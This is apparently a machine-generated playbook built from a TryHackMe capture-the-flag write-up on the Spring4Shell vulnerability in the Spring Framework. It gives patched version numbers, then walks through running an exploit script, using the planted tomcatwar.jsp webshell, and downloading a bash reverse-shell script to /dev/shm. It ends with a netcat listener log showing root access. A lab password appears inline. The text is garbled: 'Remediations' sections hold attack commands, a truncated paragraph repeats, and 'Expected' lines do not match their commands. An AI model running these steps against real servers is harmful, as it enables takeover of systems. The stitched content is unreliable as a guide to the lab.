# Spring4Shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B79C7E3F297B5027`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Spring4Shell.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Spring4Shell.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In short, the vulnerability allows attackers to upload a "webshell" (a piece of code which accepts commands from the attacker that the webserver is then tricked into executing) to the vulnerable server, achieving remote command execution

## Concept

In short, the vulnerability allows attackers to upload a "webshell" (a piece of code which accepts commands from the attacker that the webserver is then tricked into executing) to the vulnerable server, achieving remote command execution

## Objective

Reproduce the documented solution for Spring4Shell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Remediations
- Remediations (command 2)
- option 1
- option 2 (reverse/bind shell)

## Tools

curl, netcat, python, file

## Phases

### analysis: Remediations

Fortunately, patched versions of the Spring Framework have been released. To remediate Spring4Shell, ensure that you are using a version of Spring released after patch 18 of minor release 5.3 (i.e. after 5.3.18), or after patch 20 if using minor release 5.2 (i.e. after 5.2.20). ==pass: TryHackMe123!== We can easily find our target URL by checking the source code of the website homepage (view-source:http://{target_ip}/). Specifically we are looking for the "action" of the contact form (the only

```bash
unzip exploit.zip
```

**Expected:** http://{target_ip}:8080/exploit.zip

### analysis: Remediations (command 2)

Fortunately, patched versions of the Spring Framework have been released. To remediate Spring4Shell, ensure that you are using a version of Spring released after patch 18 of minor release 5.3 (i.e. after 5.3.18), or after patch 20 if using minor release 5.2 (i.e. after 5.2.20). ==pass: TryHackMe123!== We can easily find our target URL by checking the source code of the website homepage (view-source:http://{target_ip}/). Specifically we are looking for the "action" of the contact form (the only

```bash
./exploit.py http://{target_ip}/
```

**Expected:** http://{target_ip}:8080/exploit.zip

### analysis: option 1

<REDACTED_FLAG>

Documented artifact:
http://{target_ip}/tomcatwar.jsp?pwd=<REDACTED_SECRET>

### exploitation: option 2 (reverse/bind shell)

in web after cmd* like curl {target_ip}/reverse.sh -o /dev/shm/reverse.sh

Documented artifact:
#!/bin/bash
bash -i >& /dev/tcp//4444 0>&1

**Expected:** nano reverse.sh

### exploitation: option 2 (reverse/bind shell) (command 2)

in web after cmd* like curl {target_ip}/reverse.sh -o /dev/shm/reverse.sh

```bash
chmod 777 reverse.sh
```

**Expected:** nano reverse.sh

### exploitation: option 2 (reverse/bind shell) (command 3)

in web after cmd* like curl {target_ip}/reverse.sh -o /dev/shm/reverse.sh

```bash
python3 -m http.server 80
```

**Expected:** nano reverse.sh

### analysis: netcat (kali machine)

in web after cmd* ┌──(kali㉿kali)-[~/Downloads/Spring4shell] └─$ rlwrap nc -nlvp 443 listening on [any] 443 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 39178 bash: cannot set terminal process group (1): Inappropriate ioctl for device bash: no job control in this shell whoami whoami root cd /root ls ls flag.txt cat flag.txt cat flag.txt <REDACTED_FLAG>

**Expected:** rlwrap nc -nlvp 4444
...
bash /dev/shm/reverse.sh

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Spring4Shell.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Spring4Shell.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
